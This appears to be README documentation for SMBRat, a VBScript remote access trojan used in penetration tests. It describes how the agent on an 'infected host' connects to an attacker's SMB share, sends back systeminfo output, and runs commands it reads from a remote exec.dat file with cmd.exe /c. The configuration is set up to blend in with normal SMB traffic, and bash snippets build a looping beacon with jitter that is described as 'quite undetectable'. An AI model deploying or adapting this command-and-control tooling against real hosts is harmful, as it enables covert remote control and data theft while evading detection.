The Agent is a *Visual Basic Script* that runs on the infected host.

The Script connects to an *SMB Share* that is Served by the *Handler*.

It actually doesn't issue a `net use` command, but just uses the `UNC Path` of the Share (`\\hostname\ShareName\<files>`) for every file operation. This is to **avoid mounting the remote Share to a Drive Letter** (like `net use Z: \\hostname\ShareName\` would do).

### Configuration
You have to change the top 3 lines of the VBS Agent to match your setup:
```vb
ServerName = "\\172.16.47.191"  <-- Whatever you do - keep the "\\"
ShareName = "D$"                <-- Make it easy to blend in the rest of SMB traffic
ProjectName = "projectName"     <-- Arbitrary name for the Pentest you are working on
```

### Upon Execution
The script does execute in a *linear fashion* and **exits** (there is no loop in place). It runs through a routine that is roughly explained below:

----

* Is there a directory with name `ProjectName` in the Share (`ServerName`\\`ShareName\`)?
  * *NO* -> Create it

* Is there a directory with name `<hostname>-<prim_MAC>` in the `ProjectName` directory?
  * *NO* -> Create it

* Is there a file at `ServerName`\\`ShareName`\\`ProjectName`\\`<hostname>-<username>-<prim_MAC>`\\ named `checkin.dat`?
  * *NO* -> Create it and write the output of `time /t` and `date /t` in there.

* Is there a file at `\\remote_host\ShareName\projectName\<hostname>-<prim_MAC>\` named `info.dat`?
  * *NO* -> Create it and write the output of `systeminfo` in there.

* Write *Zero* bytes to the file `ServerName`\\`ShareName`\\`ProjectName`\\`<hostname>-<username>-<prim_MAC>`\\ping.dat`
  * To change the modification time of the file

* Is there a file at `ServerName`\\`ShareName`\\`ProjectName`\\`<hostname>-<username>-<prim_MAC>`\\ named `exec.dat`?
  * *NO* -> Exit

* Read the `ServerName`\\`ShareName`\\`ProjectName`\\`<hostname>-<username>-<prim_MAC>`\\`exec.dat` and execute the text contents (**not the file**) with `cmd.exe /c <contents>`

* Write the Command's output in `ServerName`\\`ShareName`\\`ProjectName`\\`<hostname>-<username>-<prim_MAC>`\\`output.dat`

* Exit
----

### Running Continuously

To create a fresh Agent which executes every second with `bash` run the following:
```bash
DELAY=1000
echo "Do While True" > agent.vbs
curl "https://raw.githubusercontent.com/operatorequals/SMBRat/master/agent.vbs" >> agent.vbs
echo "  WScript.Sleep $DELAY" >> agent.vbs
echo "Loop" >> agent.vbs
```
The `$DELAY` is in milliseconds.


If you would like some *JITTER* to go with that:
```bash
JITTER=100
DELAY=1000
echo "Do While True" > agent.vbs
curl "https://raw.githubusercontent.com/operatorequals/SMBRat/master/agent.vbs" >> agent.vbs
echo "randomize" >> agent.vbs
echo "  WScript.Sleep $DELAY+Int(($JITTER+$JITTER+1)*Rnd-$JITTER)" >> agent.vbs
echo "Loop" >> agent.vbs
```
*Doing maths in VBS is a pain, so I did for you*

An *7 second DELAY* with a *3 second JITTER* is quite undetectable while still responsive...